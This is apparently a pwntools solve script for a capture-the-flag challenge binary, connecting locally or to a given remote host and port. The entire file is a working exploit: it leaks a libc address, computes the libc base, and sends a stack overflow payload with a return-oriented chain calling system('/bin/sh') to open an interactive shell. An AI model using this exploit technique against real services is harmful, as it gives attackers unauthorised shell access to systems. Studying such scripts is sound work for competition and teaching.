from pwn import *
import sys
from ctypes import *
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall_patched"
exe = context.binary = ELF(_path, checksec=False)
libc = ELF("./libc.so.6", checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data, _arch = 64, endian = 'little'):
    return p64(_data, endian)

chall = conn()

def _sendline(_rgx, _data):
    chall.sendlineafter(_rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    for i in range(44):
        chall.recvuntil(b'0x')
    libc.address = int(chall.recv(12).decode(), 16) - 0x1255e0
    log.info(f"Libc base: {hex(libc.address)}")
    _pop_rdi = 0x400973
    payload = b'a' * 0xa0 + p(0x601800) + p(_pop_rdi) + p(next(libc.search(b'/bin/sh\x00'))) + p(_pop_rdi + 1) + p(libc.sym['system'])
    _sendline(b'authcode: ', payload)
    check()

if __name__ == "__main__":
    main()
